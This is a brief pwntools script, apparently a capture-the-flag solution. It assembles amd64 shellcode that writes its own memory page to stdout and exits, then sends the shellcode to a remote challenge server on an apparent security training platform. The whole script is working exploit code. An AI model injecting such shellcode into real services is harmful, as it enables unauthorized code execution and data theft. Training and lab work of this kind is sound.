from pwn import *
context.arch = 'amd64'

sc = asm('''
lea rsi, [rip]
and rsi, -0x1000
xor edi, edi
inc edi
mov edx, 0x1000
xor eax, eax
inc eax
syscall
xor edi, edi
mov eax, 60
syscall
''')

p = remote('71a3fe56f54d467da7f109f17498c63f.runner001.training.offensivedefensive.it', 443, ssl=True)  
p.recvuntil(b'> ')
p.send(sc)
print(p.recvall().decode(errors='replace'))